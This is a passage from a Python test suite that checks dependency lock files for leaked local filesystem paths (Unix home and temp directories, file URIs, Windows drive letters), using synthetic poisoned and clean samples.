    "/Users/example/dev/project/.venv/lib/python3.12/site-packages/pip"
)

_UNIX_LEAK_TOKENS = (
    "/Users/",
    "/home/",
    "/root/",
    "/tmp/",
    "/private/tmp/",
    "/var/folders/",
)

_FILE_URI_TOKENS = (
    "file://",
    "file:/",
)

_WINDOWS_USERS_TOKEN = "\\users\\"

# Drive-letter absolute paths such as C:\ or C:/. The leading boundary keeps
# URL schemes such as https://pypi.org/simple from matching: the drive
# letter must not be preceded by a scheme/host character.
_DRIVE_LETTER_RE = re.compile(r"(?:^|[\s\"'`=])([A-Za-z]):[\\/]")


def _provenance_violation(text: str) -> str | None:
    """Return the offending local-path token, or None when clean."""
    for token in _UNIX_LEAK_TOKENS:
        if token in text:
            return token
    lowered = text.lower()
    for token in _FILE_URI_TOKENS:
        if token in lowered:
            return token
    if _WINDOWS_USERS_TOKEN in lowered:
        return "\\Users\\"
    match = _DRIVE_LETTER_RE.search(text)
    if match:
        return f"{match.group(1)}:/"
    return None


class TestLockProvenanceHygiene:
    def test_governed_inventory_matches_implementation(self) -> None:
        assert set(LOCK_PROVENANCE_FILES) == {
            f"services/{service}/requirements.lock"
            for service in guards.GOVERNED_APP_SERVICES
        }

    def test_real_locks_carry_no_local_workstation_paths(self) -> None:
        for relative in LOCK_PROVENANCE_FILES:
            text = (REPO_ROOT / relative).read_text(encoding="utf-8")
            violation = _provenance_violation(text)
            assert violation is None, f"{relative}: {violation}"

    def test_synthetic_sentinel_is_detected(self) -> None:
        poisoned = GOOD_LOCK + f"# Toolchain: pip from {PROVENANCE_SENTINEL}\n"
        assert _provenance_violation(poisoned) == "/Users/"

    def test_synthetic_windows_drive_is_detected(self) -> None:
        poisoned = GOOD_LOCK + "# Toolchain: pip from C:\\Users\\example\\pip\n"
        violation = _provenance_violation(poisoned)
        assert violation is not None

    def test_approved_provenance_passes(self) -> None:
        clean = (
            GOOD_LOCK
            + "# Toolchain: pip 26.3 (python 3.12) on 3.12.16\n"
            + "# Index: default PyPI (https://pypi.org/simple)\n"
            + "# Consumed only by services/worker/Dockerfile.\n"
        )
        assert _provenance_violation(clean) is None
